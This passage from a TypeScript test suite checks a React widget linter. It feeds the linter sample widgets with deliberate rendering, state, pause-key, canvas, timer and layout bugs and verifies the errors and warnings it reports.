    const okRes = await runWidgetLint({ id: "t-css-var-ok", source: okCss });
    expect(okRes.errors).toEqual([]);
    expect(okRes.ok).toBe(true);
    expect((okRes.notes || []).some((n) => n.includes("overflow"))).toBe(false);
  }, 60_000);

  test("unreferenced React TS type import passes lint while unsupported runtime React import fails audit", async () => {
    const typeOk = `import { useState, CSSProperties } from "react";
export default function App() {
  const [n] = useState(1);
  const s: CSSProperties = { color: "var(--gu-text)" };
  return <div className="gu-root" style={s}>{n}</div>;
}`;
    const okRes = await runWidgetLint({ id: "t-react-type-ok", source: typeOk });
    expect(okRes.errors).toEqual([]);
    expect(okRes.ok).toBe(true);

    const badHook = `import { useState, useOptimistic } from "react";
export default function App() {
  const [n] = useState(1);
  const [opt] = useOptimistic(n);
  return <div className="gu-root">{opt}</div>;
}`;
    const badRes = await runWidgetLint({ id: "t-react-bad-hook", source: badHook });
    expect(badRes.ok).toBe(false);
    expect(badRes.errors[0].phase).toBe("audit");
    expect(badRes.errors[0].message).toContain("unsupported react import 'useOptimistic'");
    expect(badRes.errors[0].line).toBe(1);
  }, 60_000);

  test("smoke lint exercises primary action button click and catches post-start rAF crashes", async () => {
    const src = `import { useEffect, useState } from "react";
export default function App() {
  const [playing, setPlaying] = useState(false);
  useEffect(() => {
    if (!playing) return;
    let id = 0;
    let ticks = 0;
    const loop = () => {
      ticks++;
      if (ticks >= 2) throw new Error("post-start rAF boom");
      id = requestAnimationFrame(loop);
    };
    id = requestAnimationFrame(loop);
    return () => cancelAnimationFrame(id);
  }, [playing]);
  return (
    <div className="gu-root">
      <button className="gu-btn-primary" onClick={() => setPlaying(true)}>Play</button>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-click-play", source: src });
    expect(res.ok).toBe(false);
    expect(res.errors.some((e) => e.phase === "render" && e.message.includes("post-start rAF boom"))).toBe(true);
  }, 60_000);

  test("smoke lint exercises 390px mobile resize and catches narrow-viewport crashes + notes wide overflow", async () => {
    const narrowCrash = `import { useEffect, useRef } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    const onResize = () => {
      const w = document.body.clientWidth;
      if (w > 0 && w <= 400) {
        const ctx = ref.current?.getContext("2d");
        ctx?.beginPath();
        ctx?.arc(50, 50, -10, 0, Math.PI * 2);
      }
    };
    window.addEventListener("resize", onResize);
    return () => window.removeEventListener("resize", onResize);
  }, []);
  return <div className="gu-root"><canvas ref={ref} width={100} height={100} /></div>;
}`;
    const crashRes = await runWidgetLint({ id: "t-mobile-crash", source: narrowCrash });
    expect(crashRes.ok).toBe(false);
    expect(crashRes.errors.some((e) => e.phase === "render" && /negative|radius|IndexSizeError/i.test(e.message))).toBe(true);

    const wideWidget = `export default function App() {
  return <div style={{ width: "720px", height: "40px" }}>wide block</div>;
}`;
    const wideRes = await runWidgetLint({ id: "t-mobile-overflow-note", source: wideWidget });
    expect(wideRes.ok).toBe(true);
    expect(wideRes.errors).toEqual([]);
    expect((wideRes.warnings || []).some((w) => w.includes("390px") && w.includes("overflow"))).toBe(true);
  }, 60_000);

  test("LINT_PAGE_CSP blocks form navigation with form-action 'none'", () => {
    expect(LINT_PAGE_CSP).toContain("form-action 'none'");
    const html = lintPageHTML("{}", false, {});
    expect(html).toContain("form-action 'none'");
  });

  test("static audit and runtime patchGrad catch nested color-mix var(--...) and non-finite addColorStop offsets", async () => {
    // Static audit catches nested color-mix string & multi-quasi template literal.
    const nestedStatic = `import { useRef } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  const draw = (c: string) => {
    const ctx = ref.current?.getContext("2d");
    if (!ctx) return;
    const g = ctx.createLinearGradient(0, 0, 100, 0);
    g.addColorStop(0, "color-mix(in oklab, var(--gu-brand) 30%, transparent)");
    ctx.fillStyle = \`color-mix(in oklab, \${c}, var(--gu-brand))\`;
  };
  return <div className="gu-root"><canvas ref={ref} width={100} height={60} /><button onClick={() => draw("#fff")}>Draw</button></div>;
}`;
    const staticRes = await runWidgetLint({ id: "t-canvas-nested-var-static", source: nestedStatic });
    expect(staticRes.ok).toBe(false);
    const staticAudit = staticRes.errors.filter((e) => e.phase === "audit");
    expect(staticAudit.length).toBe(2);
    expect(staticAudit[0].line).toBe(8);
    expect(staticAudit[1].line).toBe(9);

    // Runtime smoke lint (patchGrad) catches dynamically constructed nested var(--...).
    const nestedRuntime = `import { useEffect, useRef } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    const ctx = ref.current?.getContext("2d");
    if (!ctx) return;
    const g = ctx.createLinearGradient(0, 0, 100, 0);
    const dynColor = ["color-mix(in oklab, ", "var(", "--gu-brand) 30%, transparent)"].join("");
    g.addColorStop(0, dynColor);
  }, []);
  return <div className="gu-root"><canvas ref={ref} width={100} height={60} /></div>;
}`;
    const runtimeVarRes = await runWidgetLint({ id: "t-canvas-nested-var-runtime", source: nestedRuntime });
    expect(runtimeVarRes.ok).toBe(false);
    expect(
      runtimeVarRes.errors.some((e) => e.phase === "render" && /SyntaxError|could not be parsed as a color/i.test(e.message)),
    ).toBe(true);

    // Runtime patchGrad throws TypeError for NaN / Infinity gradient stops (matching Chrome).
    const nanOffset = `import { useEffect, useRef } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    const ctx = ref.current?.getContext("2d");
    if (!ctx) return;
    const g = ctx.createLinearGradient(0, 0, 100, 0);
    g.addColorStop(NaN, "#ffffff");
  }, []);
  return <div className="gu-root"><canvas ref={ref} width={100} height={60} /></div>;
}`;
    const nanRes = await runWidgetLint({ id: "t-canvas-nan-stop", source: nanOffset });
    expect(nanRes.ok).toBe(false);
    expect(nanRes.errors.some((e) => e.phase === "render" && /TypeError|non-finite/i.test(e.message))).toBe(true);

    // Runtime patchGrad still throws IndexSizeError for finite out-of-range offsets.
    const oorOffset = `import { useEffect, useRef } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    const ctx = ref.current?.getContext("2d");
    if (!ctx) return;
    const g = ctx.createLinearGradient(0, 0, 100, 0);
    g.addColorStop(1.5, "#ffffff");
  }, []);
  return <div className="gu-root"><canvas ref={ref} width={100} height={60} /></div>;
}`;
    const oorRes = await runWidgetLint({ id: "t-canvas-oor-stop", source: oorOffset });
    expect(oorRes.ok).toBe(false);
    expect(oorRes.errors.some((e) => e.phase === "render" && /IndexSizeError|outside the range/i.test(e.message))).toBe(true);
  }, 60_000);
});

describe.concurrent("widget lint interactive behavioral probes & indirect/kit", () => {
  test("resolves indirect/kit in Obscura lint with hooks, components, and state hydration", async () => {
    const src = `import { useState } from "react";
import {
  cssVar,
  usePersistedState,
  KpiGrid,
  SliderField,
  SegmentedTabs,
  ChipGroup,
} from "indirect/kit";

export default function App(props: { count?: number; tab?: string; gain?: number }) {
  const [state, setState, save] = usePersistedState(
    { count: 1, tab: "a", gain: 50 },
    props,
  );
  const [tags, setTags] = useState<string[]>(["x"]);
  const brand = cssVar("--gu-brand", "rgb(45, 212, 191)");
  return (
    <div className="gu-root gu-stack">
      <div className="gu-title" style={{ color: brand }}>Kit Widget</div>
      <KpiGrid items={[{ label: "Count", value: state.count }, { label: "Gain", value: state.gain + "%" }]} />
      <SegmentedTabs
        value={state.tab}
        onChange={(tab: string) => setState({ ...state, tab })}
        options={[{ value: "a", label: "Alpha" }, { value: "b", label: "Beta" }]}
      />
      <ChipGroup
        multiple
        value={tags}
        onChange={setTags}
        options={[{ value: "x", label: "Tag X" }, { value: "y", label: "Tag Y" }]}
      />
      <SliderField
        label="Gain"
        min={0}
        max={100}
        value={state.gain}
        onChange={(gain: number) => setState({ ...state, gain })}
      />
      <button
        className="gu-btn-primary"
        onClick={() => {
          const next = { ...state, count: state.count + 1 };
          setState(next);
          save(next);
        }}
      >
        Increment
      </button>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-kit-lint", source: src, state: '{"count": 3}' });
    expect(res.errors).toEqual([]);
    expect(res.warnings).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("rejects saveState() called on mount (both static audit and indirect runtime probe)", async () => {
    // Indirect mount save (hiding behind a helper so static direct check doesn't mask runtime probe).
    const runtimeMountSave = `import { useEffect } from "react";
function persistLater(v: number) {
  window.__gu.saveState({ v });
}
export default function App(props: { v?: number }) {
  useEffect(() => {
    persistLater((props.v ?? 0) + 1);
  }, []);
  return <div className="gu-root">v={props.v ?? 0}</div>;
}`;
    const res = await runWidgetLint({ id: "t-mount-save-runtime", source: runtimeMountSave });
    expect(res.ok).toBe(false);
    expect(
      res.errors.some((e) => e.phase === "render" && e.message.includes("saveState() was called on mount/useEffect")),
    ).toBe(true);
  }, 60_000);

  test("re-mounts saved snapshot in reload hydration probe and catches reload crashes", async () => {
    const brokenReload = `import { useState } from "react";
export default function App(props: { saved?: { nested?: { value: number } } }) {
  const [n, setN] = useState(() => {
    if (props.saved) {
      // Bug: assumes saved.nested exists when hydrating from saved snapshot.
      return props.saved.nested!.value;
    }
    return 0;
  });
  return (
    <div className="gu-root">
      <span>{n}</span>
      <button
        className="gu-btn-primary"
        onClick={() => {
          setN(1);
          window.indirectUi.saveState({ saved: {} });
        }}
      >
        Play
      </button>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-reload-hydration-crash", source: brokenReload });
    expect(res.ok).toBe(false);
    expect(res.errors.some((e) => e.phase === "render")).toBe(true);
  }, 60_000);

  test("catches Pressing P (pause) wrongly triggering Game Over and passes when P pauses cleanly", async () => {
    const brokenPause = `import { useEffect, useState } from "react";
export default function App() {
  const [phase, setPhase] = useState<"idle" | "playing" | "gameover">("idle");
  const [ticks, setTicks] = useState(0);
  useEffect(() => {
    if (phase !== "playing") return;
    const id = setInterval(() => setTicks((t) => t + 1), 80);
    const onKey = (e: KeyboardEvent) => {
      if (e.code === "KeyP" || e.key === "p") setPhase("gameover");
    };
    window.addEventListener("keydown", onKey);
    return () => { clearInterval(id); window.removeEventListener("keydown", onKey); };
  }, [phase]);
  return (
    <div className="gu-game-stage">
      <div className="gu-stage-hud"><span className="gu-hud-pill" role="timer">T: {ticks}</span></div>
      <canvas width={200} height={120} />
      {phase === "idle" && <button className="gu-btn-primary" onClick={() => setPhase("playing")}>Play</button>}
      {phase === "gameover" && <div>Game Over</div>}
    </div>
  );
}`;
    const badRes = await runWidgetLint({ id: "t-pause-gameover", source: brokenPause });
    expect(badRes.ok).toBe(false);
    expect(
      badRes.errors.some((e) => e.phase === "render" && e.message.includes("Pressing P (pause) triggered Game Over instead of Pause")),
    ).toBe(true);

    const goodPause = `import { useEffect, useState } from "react";
export default function App() {
  const [phase, setPhase] = useState<"idle" | "playing" | "paused">("idle");
  const [ticks, setTicks] = useState(0);
  useEffect(() => {
    if (phase === "idle") return;
    const id = phase === "playing" ? setInterval(() => setTicks((t) => t + 1), 80) : 0;
    const onKey = (e: KeyboardEvent) => {
      if (e.code === "KeyP" || e.key === "p") {
        setPhase((p) => (p === "playing" ? "paused" : p === "paused" ? "playing" : p));
      }
    };
    window.addEventListener("keydown", onKey);
    return () => { if (id) clearInterval(id); window.removeEventListener("keydown", onKey); };
  }, [phase]);
  return (
    <div className="gu-game-stage">
      <div className="gu-stage-hud"><span className="gu-hud-pill" role="timer">T: {ticks}</span></div>
      <canvas width={200} height={120} />
      {phase === "idle" && <button className="gu-btn-primary" onClick={() => setPhase("playing")}>Play</button>}
      {phase === "paused" && <div>Paused</div>}
    </div>
  );
}`;
    const okRes = await runWidgetLint({ id: "t-pause-ok", source: goodPause });
    expect(okRes.errors).toEqual([]);
    expect(okRes.warnings).toEqual([]);
    expect(okRes.ok).toBe(true);
  }, 60_000);

  test("warns when HUD/timer text stays static across 500ms after starting a game", async () => {
    const staticHud = `import { useState } from "react";
export default function App() {
  const [started, setStarted] = useState(false);
  return (
    <div className="gu-game-stage">
      <div className="gu-stage-hud"><span className="gu-hud-pill" role="timer">00:00</span></div>
      <canvas width={200} height={120} />
      {!started && <button className="gu-btn-primary" onClick={() => setStarted(true)}>Start</button>}
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-static-hud", source: staticHud });
    expect(res.ok).toBe(true);
    expect(res.errors).toEqual([]);
    expect(
      (res.warnings || []).some((w) => w.includes("HUD/timer text stayed static across 500ms")),
    ).toBe(true);
  }, 60_000);

  test("catches NaN / Infinity when exercising range sliders at min/max extremes and NaN on mount", async () => {
    const sliderNan = `import { useState } from "react";
export default function App() {
  const [v, setV] = useState(50);
  const ratio = v / v; // NaN when slider moves to min=0!
  return (
    <div className="gu-root">
      <input type="range" min={0} max={100} value={v} onChange={(e) => setV(Number(e.target.value))} />
      <span>Ratio: {String(ratio)}</span>
    </div>
  );
}`;
    const sliderRes = await runWidgetLint({ id: "t-slider-nan", source: sliderNan });
    expect(sliderRes.ok).toBe(false);
    expect(sliderRes.errors.some((e) => e.phase === "render" && e.message.includes('"NaN"'))).toBe(true);

    const mountObj = `export default function App() {
  const broken = { a: 1 };
  return <div className="gu-root">Value: {String(broken)}</div>;
}`;
    const objRes = await runWidgetLint({ id: "t-object-object", source: mountObj });
    expect(objRes.ok).toBe(false);
    expect(objRes.errors.some((e) => e.phase === "render" && e.message.includes("[object Object]"))).toBe(true);
  }, 60_000);

  test("exercises tabs, form submit, and [role='button'] pointerdown and catches crashes", async () => {
    const tabCrash = `import { useState } from "react";
export default function App() {
  const [tab, setTab] = useState("a");
  if (tab === "b") throw new Error("tab b boom");
  return (
    <div className="gu-root">
      <div className="gu-tabs" role="tablist">
        <button role="tab" aria-selected={tab === "a"} onClick={() => setTab("a")}>Tab A</button>
        <button role="tab" aria-selected={tab === "b"} onClick={() => setTab("b")}>Tab B</button>
      </div>
    </div>
  );
}`;
    const tabRes = await runWidgetLint({ id: "t-tab-crash", source: tabCrash });
    expect(tabRes.ok).toBe(false);
    expect(tabRes.errors.some((e) => e.phase === "render" && e.message.includes("tab b boom"))).toBe(true);

    const padCrash = `export default function App() {
  return (
    <div className="gu-root">
      <div
        role="button"
        tabIndex={0}
        style={{ width: 60, height: 40 }}
        onPointerDown={() => { throw new Error("piano key boom"); }}
      >
        C4
      </div>
    </div>
  );
}`;
    const padRes = await runWidgetLint({ id: "t-pad-crash", source: padCrash });
    expect(padRes.ok).toBe(false);
    expect(padRes.errors.some((e) => e.phase === "render" && e.message.includes("piano key boom"))).toBe(true);
  }, 60_000);

  test("detects leaked setInterval and unclosed AudioContext after unmount", async () => {
    const leaky = `import { useEffect } from "react";
export default function App() {
  useEffect(() => {
    setInterval(() => {}, 50);
    const AC = window.AudioContext || (window as any).webkitAudioContext;
    if (AC) new AC();
  }, []);
  return <div className="gu-root">leaky widget</div>;
}`;
    const res = await runWidgetLint({ id: "t-resource-leak", source: leaky });
    expect(res.ok).toBe(true);
    expect(res.errors).toEqual([]);
    expect((res.warnings || []).some((w) => w.includes("setInterval"))).toBe(true);
    expect((res.warnings || []).some((w) => w.includes("AudioContext"))).toBe(true);
  }, 60_000);

  test("surfaces layout defects, inline border shorthand warning, and console.error warnings", async () => {
    const defects = `import { useEffect } from "react";
export default function App() {
  useEffect(() => {
    console.error("Warning: Each child in a list should have a unique key prop");
  }, []);
  return (
    <div className="gu-root">
      <div className="gu-kpi gu-kpi-item" style={{ borderColor: "var(--gu-brand)", border: "1px solid var(--gu-line)" }}>
        Combined KPI
      </div>
      <div style={{ position: "relative", width: 200, height: 120 }}>
        <div className="gu-stage-hud" style={{ position: "absolute", top: 0, left: 0, width: 100, height: 40 }}>HUD</div>
        <div className="leaflet-control-zoom" style={{ position: "absolute", top: 10, left: 10, width: 32, height: 60 }}>+</div>
      </div>
      <div className="gu-hud-pill" style={{ width: 40, height: 20, overflow: "hidden", whiteSpace: "nowrap" }}>
        Very long clipped HUD pill label text
      </div>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-layout-warnings", source: defects });
    expect(res.ok).toBe(true);
    expect(res.errors).toEqual([]);
    const warns = res.warnings || [];
    expect(warns.some((w) => w.includes("border") && w.includes("borderColor"))).toBe(true);
    expect(warns.some((w) => w.includes("console.error:"))).toBe(true);
    expect(warns.some((w) => w.includes(".gu-kpi") && w.includes(".gu-kpi-item"))).toBe(true);
    expect(warns.some((w) => w.includes(".gu-stage-hud overlaps .leaflet-control-zoom"))).toBe(true);
    expect(warns.some((w) => w.includes(".gu-hud-pill text is clipped"))).toBe(true);
  }, 60_000);

  test("Chart.js animated scriptable createLinearGradient via useChart passes lint cleanly (non-enumerable CanvasGradient prototype)", async () => {
    const src = `import { useRef, useCallback } from "react";
import { useChart, cssVar } from "indirect/kit";

export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  const build = useCallback(() => {
    const accent = cssVar("--gu-chart-1", "rgb(56, 189, 174)");
    return {
      type: "line" as const,
      data: {
        labels: ["Q1", "Q2", "Q3"],
        datasets: [
          {
            label: "MRR",
            data: [120, 165, 210],
            borderColor: accent,
            backgroundColor: (ctx: any) => {
              const area = ctx.chart.chartArea;
              if (!area) return "rgba(56,189,174,0.12)";
              const g = ctx.chart.ctx.createLinearGradient(0, area.top, 0, area.bottom);
              g.addColorStop(0, "rgba(56,189,174,0.32)");
              g.addColorStop(1, "rgba(56,189,174,0.02)");
              return g;
            },
            fill: true,
            tension: 0.3,
          },
        ],
      },
      options: {
        responsive: true,
        maintainAspectRatio: false,
      },
    };
  }, []);
  useChart(ref, build, []);
  return (
    <div className="gu-root">
      <div style={{ position: "relative", height: 200 }}>
        <canvas ref={ref} />
      </div>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-chart-gradient", source: src });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("catches blank WebGL canvas (0 draw calls) as render error and stuck Pause on 2nd KeyP as warning", async () => {
    const blank3d = `import { useEffect, useRef } from "react";
import * as THREE from "three";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  useEffect(() => {
    const r = new THREE.WebGLRenderer({ canvas: ref.current! });
    r.setSize(320, 200, false);
    return () => r.dispose();
  }, []);
  return <div className="gu-root"><canvas ref={ref} width={320} height={200} /></div>;
}`;
    const blankRes = await runWidgetLint({ id: "t-blank-3d", source: blank3d });
    expect(blankRes.ok).toBe(false);
    expect(blankRes.errors.some((e) => e.message.includes("WebGL canvas is completely blank"))).toBe(true);

    const stuckPause = `import { useEffect, useState } from "react";
export default function App() {
  const [phase, setPhase] = useState<"menu" | "play" | "paused">("menu");
  const [score, setScore] = useState(0);
  useEffect(() => {
    if (phase !== "play") return;
    const id = setInterval(() => setScore((s) => s + 1), 80);
    const onKey = (e: KeyboardEvent) => {
      if (e.code === "KeyP") setPhase("paused"); // Bug: listener removed when paused!
    };
    window.addEventListener("keydown", onKey);
    return () => { clearInterval(id); window.removeEventListener("keydown", onKey); };
  }, [phase]);
  return (
    <div className="gu-game-stage">
      <div className="gu-stage-hud"><span className="gu-hud-pill">Score {score}</span></div>
      {phase === "menu" && <button className="gu-btn gu-btn-primary" onClick={() => setPhase("play")}>Play</button>}
      {phase === "paused" && <div>PAUSED</div>}
    </div>
  );
}`;
    const pauseRes = await runWidgetLint({ id: "t-stuck-pause", source: stuckPause });
    expect(pauseRes.ok).toBe(true);
    expect((pauseRes.warnings || []).some((w) => w.includes("did not resume from Pause"))).toBe(true);
  }, 60_000);

  test("WIDGET_BASE_CSS lives in <head> and survives reload hydration probe without losing --gu-* tokens", async () => {
    const html = lintPageHTML("{}", false, {});
    const headEnd = html.indexOf("</head>");
    const styleStart = html.indexOf("<style>");
    expect(styleStart).toBeGreaterThan(-1);
    expect(headEnd).toBeGreaterThan(styleStart);

    const src = `import { useEffect, useState } from "react";
export default function App(props: { reloaded?: boolean }) {
  const [n, setN] = useState(props.reloaded ? 1 : 0);
  useEffect(() => {
    if (props.reloaded) {
      const brand = getComputedStyle(document.documentElement).getPropertyValue("--gu-brand").trim();
      if (!brand) throw new Error("--gu-brand CSS token was wiped during reload hydration");
    }
  }, [props.reloaded]);
  return (
    <div className="gu-root">
      <span>n={n}</span>
      <button
        className="gu-btn-primary"
        onClick={() => {
          setN(1);
          window.indirectUi.saveState({ reloaded: true });
        }}
      >
        Save
      </button>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-style-survives-reload", source: src });
    expect(res.errors).toEqual([]);
    expect(res.warnings).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("detects 2D canvas animation outside top-left 48x48 corner and avoids false static-HUD warnings on live arcade games and whole-second countdowns", async () => {
    // Draws ONLY in the center of a 300x200 canvas (top-left 48x48 stays empty!)
    // and shows a score-only .gu-hud-pill at Score 0.
    const centerAnimated = `import { useEffect, useRef, useState } from "react";
export default function App() {
  const ref = useRef<HTMLCanvasElement | null>(null);
  const [started, setStarted] = useState(false);
  useEffect(() => {
    if (!started) return;
    let raf = 0;
    let step = 0;
    const draw = () => {
      step++;
      const ctx = ref.current?.getContext("2d");
      if (ctx) {
        ctx.clearRect(0, 0, 300, 200);
        // Animate strictly around the center (150, 100), leaving (0..48, 0..48) untouched.
        ctx.fillStyle = "rgb(" + ((step * 17) % 256) + "," + ((step * 31) % 256) + ",180)";
        ctx.fillRect(130, 80, 40, 40);
      }
      raf = requestAnimationFrame(draw);
    };
    raf = requestAnimationFrame(draw);
    return () => cancelAnimationFrame(raf);
  }, [started]);
  return (
    <div className="gu-game-stage">
      <div className="gu-stage-hud"><span className="gu-hud-pill">Score: 0</span></div>
      <canvas ref={ref} width={300} height={200} />
      {!started && <button className="gu-btn-primary" onClick={() => setStarted(true)}>Play</button>}
    </div>
  );
}`;
    const animRes = await runWidgetLint({ id: "t-center-2d-anim", source: centerAnimated });
    expect(animRes.errors).toEqual([]);
    expect(animRes.warnings).toEqual([]);
    expect(animRes.ok).toBe(true);
    expect((animRes.notes || []).some((n) => n.includes("canvas updated across 500ms"))).toBe(true);

    // Whole-second MM:SS and H:MM:SS useCountdown timers must NOT trigger static HUD warning.
    const countdownSrc = `import { useCountdown } from "indirect/kit";
export default function App() {
  const cd = useCountdown(30);
  return (
    <div className="gu-root">
      <span className="gu-hud-pill" role="timer">{cd.display}</span>
      <button className="gu-btn-primary" onClick={cd.start}>Start</button>
    </div>
  );
}`;
    const cdRes = await runWidgetLint({ id: "t-countdown-mmss", source: countdownSrc });
    expect(cdRes.errors).toEqual([]);
    expect(cdRes.warnings).toEqual([]);
    expect(cdRes.ok).toBe(true);

    const longCountdownSrc = `import { useCountdown } from "indirect/kit";
export default function App() {
  const cd = useCountdown(3665);
  return (
    <div className="gu-root">
      <span className="gu-hud-pill" role="timer">{cd.display}</span>
      <button className="gu-btn-primary" onClick={cd.start}>Start</button>
    </div>
  );
}`;
    const longCdRes = await runWidgetLint({ id: "t-countdown-hmmss", source: longCountdownSrc });
    expect(longCdRes.errors).toEqual([]);
    expect(longCdRes.warnings).toEqual([]);
    expect(longCdRes.ok).toBe(true);
  }, 60_000);

  test("reload hydration probe merges initial fence state with partial saveState snapshot", async () => {
    const src = `import { useEffect, useState } from "react";
export default function App(props: { items: string[]; selected: string }) {
  const [selected, setSelected] = useState(props.selected);
  useEffect(() => {
    if (!Array.isArray(props.items) || props.items.length !== 2 || props.items[0] !== "a" || props.items[1] !== "b") {
      throw new Error("reload hydration wiped initial props.items: " + JSON.stringify(props));
    }
  }, [props.items]);
  return (
    <div className="gu-root">
      <div>Items: {props.items.join(",")} | Selected: {selected}</div>
      <button
        className="gu-btn-primary"
        onClick={() => {
          setSelected("b");
          window.indirectUi.saveState({ selected: "b" });
        }}
      >
        Pick B
      </button>
    </div>
  );
}`;
    const res = await runWidgetLint({
      id: "t-reload-merge-initial-state",
      source: src,
      state: JSON.stringify({ items: ["a", "b"], selected: "a" }),
    });
    expect(res.errors).toEqual([]);
    expect(res.warnings).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);

  test("ignores pre-existing Infinity prose on slider extremes, non-overlapping flex stage HUD children, and idle GSAP ticker on unmount", async () => {
    const src = `import { useEffect, useRef, useState } from "react";
import gsap from "gsap";
export default function App() {
  const [val, setVal] = useState(50);
  const boxRef = useRef<HTMLDivElement | null>(null);
  useEffect(() => {
    const ctx = gsap.context(() => {
      if (boxRef.current) gsap.to(boxRef.current, { x: 8, duration: 0.2 });
    });
    return () => ctx.revert();
  }, []);
  return (
    <div className="gu-root">
      <div ref={boxRef}>Focus range: 0 to Infinity</div>
      <input type="range" min={1} max={100} value={val} onChange={(e) => setVal(Number(e.target.value))} />
      <span>Current: {val}</span>
      <div style={{ position: "relative", width: 320, height: 120 }}>
        <div
          className="gu-stage-hud"
          style={{ position: "absolute", top: 0, left: 0, right: 0, display: "flex", justifyContent: "flex-end", pointerEvents: "none" }}
        >
          <span className="gu-hud-pill" style={{ width: 60, height: 24 }}>Right</span>
        </div>
        <div className="leaflet-control-zoom" style={{ position: "absolute", top: 4, left: 4, width: 32, height: 60 }}>+</div>
      </div>
    </div>
  );
}`;
    const res = await runWidgetLint({ id: "t-lint-p2-clean", source: src });
    expect(res.errors).toEqual([]);
    expect(res.warnings).toEqual([]);
    expect(res.ok).toBe(true);
  }, 60_000);
});
